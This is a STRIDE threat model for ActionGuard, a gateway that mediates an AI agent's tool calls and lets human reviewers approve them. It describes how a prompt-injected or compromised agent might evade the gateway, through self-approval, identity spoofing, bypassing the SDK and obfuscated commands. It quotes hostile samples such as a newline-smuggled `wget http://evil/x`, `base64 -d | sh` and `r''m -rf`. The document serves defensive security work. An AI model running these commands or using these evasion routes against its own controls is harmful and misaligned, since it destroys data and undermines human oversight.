# Threat Model

**Method:** STRIDE (Spoofing, Tampering, Repudiation, Information disclosure, Denial of service, Elevation of privilege), applied both to ActionGuard itself and to the agent ecosystem it protects. Mitigations name the actual mechanism in the code. Anything not implemented is marked as **future work**.

---

## 1. System summary

An AI agent proposes tool calls. The SDK (`Guard`) submits each call to the gateway (`POST /v1/actions`). The engine returns `allow`/`review`/`deny`. Reviewers use the dashboard with an admin bearer token. All decisions are written to SQLite: the `actions` table plus the hash-chained `audit` table. Details: [Architecture](02-architecture.md).

## 2. Assets

| ID | Asset | Why it matters |
|---|---|---|
| AS-1 | Protected resources: files, SSH/cloud credentials, databases, outbound network, email, payment accounts | The damage an agent can do |
| AS-2 | Admin token (`ACTIONGUARD_ADMIN_TOKEN`) | Grants approve/reject, lockdown, policy reload |
| AS-3 | Policy file (`actionguard/policies/default.json`) | Defines what is allowed |
| AS-4 | Audit ledger (`audit` table) | Evidence of what happened; integrity is the security property |
| AS-5 | Action state (`actions` table) | Current status of each action, including pending approvals |
| AS-6 | Engine runtime state | Lockdown flag, rate-limit windows (memory only) |
| AS-7 | Gateway availability | Fail-closed design: if it is down, agents stop |
| AS-8 | Action arguments in storage | May contain secrets or PII that the agent tried to send |

## 3. Trust boundaries

```mermaid
flowchart LR
    subgraph Untrusted["Untrusted content (TB-1)"]
        Web["Web pages, emails, files, tool outputs"]
    end
    subgraph AgentZone["Agent process: assumed compromisable (TB-2)"]
        LLM["LLM agent"]
        SDK["Guard SDK (PEP)"]
        Tools["Tool functions"]
    end
    subgraph GatewayZone["Gateway process: trusted (TB-3)"]
        GW["Gateway + Engine (PDP)"]
    end
    subgraph Storage["Host filesystem (TB-4)"]
        DB[("actionguard.db")]
        POL[("policy JSON")]
    end
    subgraph AdminZone["Admin browser (TB-5)"]
        Dash["Dashboard + admin token"]
    end
    World["External systems: shell, DB, network, payments"]

    Web -- "prompt injection" --> LLM
    LLM --> SDK
    SDK -- "HTTP, no token" --> GW
    SDK --> Tools --> World
    Dash -- "HTTP + Bearer token" --> GW
    GW --> DB
    GW --> POL
```

| Boundary | Crossing | Control |
|---|---|---|
| TB-1 → TB-2 | Untrusted text enters the model context | **None in ActionGuard** (prompt-level guardrails are complementary) |
| TB-2 → TB-3 | Agent submits action | Input validation (`NAME_RX`, object `args`, 1 MB limit); no privileges granted |
| TB-2 → World | Tool executes | Only after an `allowed`/`approved` verdict, **if** the tool is SDK-wrapped |
| TB-5 → TB-3 | Admin commands | Bearer token, `hmac.compare_digest` |
| TB-3 → TB-4 | Persistence | Transactions; hash chain on `audit` |

## 4. Attacker profiles

| ID | Profile | Capabilities | Goal |
|---|---|---|---|
| ATK-1 | **Prompt-injected agent** | Fully controls the tool name and arguments the LLM proposes. Uses the SDK. No admin token, no code execution outside tools | Steal credentials, exfiltrate data, destroy resources, move money, approve itself |
| ATK-2 | **Malicious insider** | Shell access to the host and write access to `actionguard.db` and the policy file. May know the admin token | Perform a forbidden action and erase the evidence; weaken the policy |
| ATK-3 | **Compromised agent host** | Arbitrary code execution as the agent's OS user (e.g. via a malicious package or an allowed command) | Bypass the SDK, read local endpoints, steal the token from env or URL, tamper with files |
| ATK-4 | **Faulty agent** (non-malicious) | Loops, hallucinates destructive commands | Accidental damage, resource exhaustion |

## 5. STRIDE threat table

Residual risk: **L** low, **M** medium, **H** high.

| ID | Threat | STRIDE | Attacker | Mitigation in ActionGuard | Residual |
|---|---|---|---|---|---|
| T-01 | Agent approves its own pending action via `POST /v1/actions/{id}/approve` | E | ATK-1 | **v1.1:** role-based credentials; approve/reject need the reviewer role and an agent token gets `403` (`test_human_approval_flow`, `test_authorization_matrix`) | **L** |
| T-02 | Agent uses another agent's name or rotates names to escape its rate limit or misattribute actions | S | ATK-1, ATK-3 | **v1.1 (#6):** identity comes from a per-agent credential; a body `agent` naming someone else gets `403`; the rate limit is keyed on the authenticated principal (`test_spoofed_identity_rejected`, `test_rate_limit_follows_the_credential`) | **L** |
| T-03 | Admin token disclosed through the `?token=` URL (browser history, screen share), or the well-known default `demo-admin-token` used outside demos | S / I | ATK-2, ATK-3 | **v1.1 (#6):** no token in URLs; the dashboard exchanges a token for an HttpOnly `SameSite=Strict` cookie; demo tokens exist only with an explicit `--demo` flag, and without credentials the gateway refuses to start | **L** (demo mode is still public by design) |
| T-04 | `ACTIONGUARD_ADMIN_TOKEN` set to an empty string, so that an empty `Authorization` header would compare equal and **anyone would be admin** | E | ATK-1, ATK-3 | 1.0: fixed by D-1. **v1.1:** there is no shared admin token any more; credentials are per-principal SHA-256 hashes, and the gateway refuses to start without `--principals` or an explicit `--demo` | **L** |
| T-05 | Editing a past audit record to hide an action | T | ATK-2 | Hash chain; with an audit key (#11) every record is HMAC-SHA256 under a key outside the database; `GET /v1/audit/verify` reports `broken_at` and `reason` (shown live with `demo/tamper.py`; `test_audit_chain_detects_tampering`, `test_tamper_demo_is_still_detected`) | **L** with a key; **M** for legacy records |
| T-06 | Recomputing the whole chain after an edit, or deleting the newest records | T | ATK-2 | **#11:** a DB-only attacker cannot recompute an HMAC (`test_edited_payload_with_recomputed_hashes_fails`), nor rewrite authenticated records as legacy after an authenticated one (`test_downgrade_to_recomputed_legacy_fails`). Deleting records covered by an externally kept checkpoint is detected (`test_tail_deletion_relative_to_checkpoint_is_detected`) | **M**: records written after the newest retained checkpoint can still be deleted, and a ledger rewritten entirely as legacy reads as legacy unless a checkpoint covers it; the `guarantee` sentence says so |
| T-07 | Editing or deleting rows in the mutable `actions` table (e.g. changing `denied` to `approved`) | T | ATK-2 | **#11:** verification replays every action's audit events and compares them with `actions.status` and `executions.state`; any difference fails (`test_changing_only_action_status_fails_reconciliation`) | **L** when the ledger itself verifies |
| T-08 | Weakening the policy file and reloading or restarting | T / E | ATK-2 | Reload needs an admin credential and writes a `policy_reloaded` event with old and new policy digests; **v1.1 (#3):** every evaluation records the policy digest, so a restart with an edited file is visible as a digest change in the audit log | **M**: the file itself is not signed |
| T-09 | Restarting the gateway to clear an active lockdown | T | ATK-2, ATK-3 | **v1.1 (#8):** lockdown is persisted in the `settings` table and restored before requests are accepted (`test_lockdown_survives_restart`) | **L** |
| T-10 | Reviewer denies having approved something | R | ATK-2 | **v1.1 (#6):** `decided_by` is the authenticated reviewer's principal name; a `by` field is ignored | **L–M**: tokens can still be shared between people |
| T-11 | Agent operator claims the agent never attempted an action | R | any | Every evaluation is logged (`evaluated`) **before** the tool runs | **L** |
| T-12 | Local processes read `/v1/actions`, `/v1/events`, `/v1/policy` without auth: arguments may hold secrets (e.g. the AWS key in a denied exfiltration attempt is stored verbatim), and the policy reveals evasion targets | I | ATK-3 | **v1.1 (#6, #7):** all read endpoints need a reviewer credential (agents see only their own actions); arguments are redacted before storage, API responses and SSE (`test_secrets_never_leave_the_gateway`) | **L–M**: free-text secret detection is pattern based |
| T-13 | Data exfiltrated through an *allowed* channel (internal email, query string to an allow-listed domain) | I | ATK-1 | `deny-secret-exfiltration`, `flag-pii`, `flag-env-file`, `deny-credential-access` scan the whole argument JSON | **M**: content-pattern detection is incomplete by nature |
| T-14 | Flooding the gateway, or very large bodies | D | ATK-1, ATK-4 | 1,000,000-byte body limit; per-agent rate limit (20 / 10 s) | **M**: rate-limited calls are still stored, so the DB can grow; name rotation defeats per-agent limits (T-02) |
| T-15 | Opening many `/v1/events` connections (one thread each) | D | ATK-3 | **v1.1:** `/v1/events` needs a reviewer credential; each subscriber queue is bounded (1,000 messages) and a slow consumer is dropped instead of blocking agents | **L** |
| T-16 | Gateway outage stops all agents | D | any | Intended fail-closed behaviour | Availability trade-off accepted |
| T-17 | Catastrophic regex backtracking (ReDoS) on attacker-controlled arguments | D | ATK-1 | Patterns are written by the admin, not taken from requests; default patterns are simple | **L** |
| T-18 | Destructive command disguised to evade deny regexes (base64, `$VAR` expansion, quoting such as `r''m`, alternative tools such as `find / -delete`) | E | ATK-1 | Allow rules are anchored allow-lists, and anything not allowed falls to `default_decision: review` (verified: `echo Y21k \| base64 -d \| sh` → review, `r''m -rf /tmp/x` → review) | **M**: a human must catch it, and reviewer fatigue applies |
| T-19 | Newline smuggling past `allow-safe-shell`: `"git status\nwget http://evil/x -O /tmp/x"` | E | ATK-1 | **Fixed (D-2):** arguments must start with a literal space and come from `` [^;&\|`$<>\n\r]* ``, and the pattern is anchored with `\Z` (true end of string, unlike `$`). The probe now falls to `default` → `review` (`test_known_bypasses_closed`) | **L** |
| T-20 | Multiple recipients in `send_email(to="evil@attacker.io, cfo@acme.com")` treated as internal and skipping review | E / I | ATK-1 | **Fixed (D-3):** `allow-internal-email` now matches a single recipient only (`^[^,;\s]+@acme\.com$`), and `review-external-email` matches everything else (`^(?![^,;\s]+@acme\.com$)`). Any recipient list goes to review, risk 30 (`test_known_bypasses_closed`) | **L** |
| T-21 | Agent with raw access to the capability (direct `subprocess`, raw HTTP client, DB credentials) bypasses the SDK entirely | E | ATK-3 (or ATK-1 if the agent has a generic code-exec tool) | **#9/#10:** for `transfer_funds` and `read_workspace` the gateway executes the call itself, and the reference deployment (`deployment/`) gives the agent no service token, no route to the service (separate internal networks) and no gateway files; `check_isolation.py` checks from inside the agent container (CI job `deployment`) that the payments service's name does not resolve, that there is no route out, that no service token is in the environment, and that the gateway's database, payloads, audit key, principals, policy and workspace are not present or not readable there; it does not prove that no other path to the service exists | **L** for those two capabilities in the reference deployment; **H** for any other tool or topology |
| T-22 | Approving after the deadline, before anything has expired the overdue action | T | ATK-2 | 1.0: `resolve` expired overdue actions first (D-5). **v1.1:** the deadline, pending status and lockdown are checked inside the approving `UPDATE`, and a background worker expires overdue actions every second | **L** |
| T-23 | Reviewer socially engineered into approving (convincing memo text) | S / E | ATK-1 | Reasons, rule ids and risk shown next to Approve/Reject | **M** |
| T-24 | Workspace read escapes the root via an absolute path, `..`, a symlinked file or directory, a hard link, or a directory replaced by a symlink between check and read (TOCTOU) | I / E | ATK-1, ATK-3 | **#10:** `read_workspace` walks the path component by component with `O_NOFOLLOW` relative to the parent descriptor and requires a single-link regular file (`tests/test_workspace.py`, incl. `test_racing_replacement_never_reads_outside`; `check_isolation.py` escape checks) | **L**: a mount point placed inside the workspace on the host is still followed |
| T-25 | Agent reads the gateway's policy, principals, database, payloads or audit key to learn evasion targets, forge records or replay payloads | I / T | ATK-3 | **#10:** in the reference deployment those files exist only in the gateway container (volume and read-only mounts); the agent runs as another uid with none of them mounted (`check_isolation.py`) | **L** in the reference deployment; **M** on a shared host where the agent runs as the gateway's user |

## 6. Mapping to OWASP Top 10 for LLM Applications (2025)

| OWASP item | Relevance | How ActionGuard addresses it |
|---|---|---|
| **LLM01 Prompt Injection** | Indirect injection makes the agent call harmful tools (demo scenario 2) | Does not detect the injection. It limits the *consequences*: credential reads denied, secret exfiltration denied, `.env` held for review |
| **LLM02 Sensitive Information Disclosure** | Agent leaks secrets or PII through tools | `deny-credential-access`, `deny-secret-exfiltration`, `flag-env-file`, `flag-pii` |
| LLM03 Supply Chain | Compromised dependencies | The gateway has zero third-party runtime dependencies (stdlib only). Agent dependencies are out of scope |
| LLM04 Data and Model Poisoning | Poisoned model behaves badly | Indirect: whatever the model's cause, its tool calls are still mediated |
| **LLM05 Improper Output Handling** | Model output (shell, SQL) passed to interpreters unchecked | Generated commands and SQL are checked by policy before execution (`deny-destructive-sql`, `deny-remote-code-exec`, ...) |
| **LLM06 Excessive Agency** | Too much functionality, permission or autonomy | Core purpose: complete mediation of wrapped tools, allow-lists, human approval for high-impact actions, kill switch, audit |
| LLM07 System Prompt Leakage | n/a | Not addressed |
| LLM08 Vector and Embedding Weaknesses | n/a | Not addressed |
| LLM09 Misinformation | n/a | Not addressed |
| **LLM10 Unbounded Consumption** | Runaway loops, cost blow-ups | Per-agent rate limit (`rate-limit`, 20 / 10 s), demo scenario 5 |

## 7. Known limitations

These are inherent to the current design. They are stated explicitly so the panel can see the boundaries of the claims.

1. **Regex policies can be evaded by obfuscation.** Deny rules match text patterns. Base64-encoded payloads, shell variable expansion (`$a$b`), quoting tricks (`r''m`), Unicode look-alikes or functionally equivalent commands (`find / -delete` instead of `rm -rf /`) do not match the deny list. The defence in depth is that allow rules are narrow, anchored allow-lists and the policy default is `review`, so unrecognised commands go to a human instead of executing. A semantic parser for shell and SQL (e.g. an AST-based check) is future work.
2. **The SDK is cooperative.** Enforcement happens inside the agent process. An agent, or code it runs, that has raw access to the underlying capability can simply not call the SDK. The architectural mitigation now exists for two capabilities: the gateway executes `transfer_funds` and `read_workspace` itself (#9), and `deployment/` (#10) is a tested topology where the agent's only path to them is the gateway. It is not host-wide protection: other tools, and other deployments, still rely on the cooperative SDK. Generic shell, SQL and broad HTTP adapters need their own capability-specific designs.
3. **Read endpoints (fixed in 1.1).** All reads now need a credential, agents see only their own actions, and arguments are redacted. Redaction of free text is pattern based and cannot be complete; fields named as sensitive are always removed.
4. **The rate limiter is in memory and per process.** It resets on restart and is not shared across gateway replicas. Since 1.1 it is keyed by the authenticated principal.
5. **The audit ledger detects tampering but does not prevent it** (#11 narrows what goes undetected). The trust boundary: the **key file** and the **retained checkpoints** are trusted; the SQLite file is not. With `--audit-key-file`, records are HMAC-authenticated, so an attacker who can write the database but cannot read the key cannot edit, forge or re-chain a record without verification failing. HMAC alone cannot detect **tail truncation**: deleting the newest records leaves a valid shorter chain. That is closed only up to the newest **checkpoint** kept outside the gateway host (export one at least daily and after every review session to a separate repository, a WORM bucket, or a printed and signed copy; see the user manual §2). Records written after it are not covered. Limits: anyone who can read the key file (the gateway's own user, root) can forge records, so the key must be readable only by the gateway process user and is not a defence against a compromised gateway; legacy (v1) records from before a key was configured stay only hash-chained; a ledger rewritten entirely as legacy reads as "0 authenticated" and only a checkpoint shows the rewrite. **Key rotation:** `--gen-audit-key` on the existing file adds a new current key and keeps the old ones; verification needs every key id still present in the ledger, and losing one makes its records fail with "unknown key id". Verification also reconciles action and execution rows with the ledger. Every result carries a `guarantee` sentence stating which of these hold.
6. **Lockdown persistence (fixed in 1.1).** Lockdown survives restarts and revokes pending approvals.
7. **Individual identities (fixed in 1.1).** Agents, reviewers and admins each hold their own credential; there is still no SSO, MFA or key rotation schedule.
8. **No TLS.** The prototype is for loopback use. Remote deployment needs TLS and authenticated agents.

## 8. Defects found during threat modelling and their resolution

These defects were found by our own review and probing (see [Test plan §6](05-test-plan.md#6-exploratory-security-probes-engine-default-policy)). Most have since been fixed in code, and each fix was re-checked with the original attack input. The matching test-plan entries are in the [defect log](05-test-plan.md#92-logged-defects).

| ID | Location | Defect | Resolution | Status |
|---|---|---|---|---|
| D-1 | `server.py` `main` / `_is_admin` | `ACTIONGUARD_ADMIN_TOKEN=""` made every request admin (an empty header compared equal to an empty token) | `_is_admin` returns `False` when the token is empty; `main` treats an empty env var as unset and falls back to `demo-admin-token` with the startup warning | Fixed |
| D-2 | `actionguard/policies/default.json` `allow-safe-shell` | Newline was not excluded from the argument class, so `git status\n<any command>` was allowed | Arguments must be a literal space followed by `` [^;&\|`$<>\n\r]* ``, anchored with `\Z`. Regression test: `test_known_bypasses_closed` | Fixed; Superseded in 1.1: `allow-safe-shell` is now a fixed list of commands (issue #4) |
| D-3 | `actionguard/policies/default.json` `allow-internal-email` / `review-external-email` | A recipient list ending with an `@acme.com` address was treated as internal | Allow only a single recipient (`^[^,;\s]+@acme\.com$`); review anything else (`^(?![^,;\s]+@acme\.com$)`). Regression test: `test_known_bypasses_closed` | Fixed |
| D-4 | `actionguard/policies/default.json` `allow-small-payments` | A negative `amount` was allowed with no review | The rule now requires `"when": {"amount": "^\\d+(\\.\\d+)?$"}`, so negative or non-numeric amounts match no allow rule and fall to `default_decision: review`. A zero amount still matches. Regression test: `test_known_bypasses_closed` | Fixed; Superseded in 1.1: the rule is now `allow-vendor-payments`, which also requires an `ACME-VENDOR-nnnn` account (issue #4) |
| D-5 | `server.py` `Gateway.resolve` | Approve/reject did not run expiry first, so an overdue action could still be approved | 1.0: `resolve` called `expire()` first. 1.1: the deadline is checked inside the approving `UPDATE` itself, so no race remains (issue #8) | Fixed |
| D-6 | `engine.py` `_compile`, `server.py` reload handler | A non-integer rule `risk` raised an uncaught `ValueError` on reload, so the client got no HTTP response | `risk` is converted by `_int`, which raises `PolicyError`; the reload handler catches any exception, keeps the old policy and returns `400`. Regression test: `test_known_bypasses_closed` (the `PolicyError`) | Fixed; Superseded in 1.1: full policy validation at load time raises `PolicyError` for any non-integer risk (issue #3) |
| D-7 | `server.py` `_json_body` | The 400 for a body over 1 MB is sent without reading the body, so the client may see a connection reset instead of the 400 | None yet. The request is still rejected, and the SDK fails closed | Open (minor) |
| D-8 | `engine.py` / `server.py` | Lockdown is held in memory and is lost on restart (T-09) | Persisted in `settings`, restored at startup (issue #8) | Fixed in 1.1 |
| D-9 | `store.py` | Concurrent readers shared one SQLite connection without the lock; under 32 threads some submissions returned `None` | Every statement runs under one re-entrant lock; the new record is read inside the insert transaction (issue #2, `test_concurrent_submissions_each_get_their_own_record`) | Fixed in 1.1 |
| D-10 | `policies/default.json` | Overly broad allow rules (any `SELECT`, `pytest <file>`, `git diff <paths>`, writes to trusted hosts, payments to any account, `DROP/**/TABLE`) | Conservative default policy; permissive rules moved to `demo.json` (issue #4, `DefaultPolicyTests`) | Fixed in 1.1 |
| D-11 | `engine.py` | Partial policy validation (e.g. `review_threshold: "high"` crashed evaluation) | Full validation at load time (issue #3, `PolicyValidationTests`) | Fixed in 1.1 |
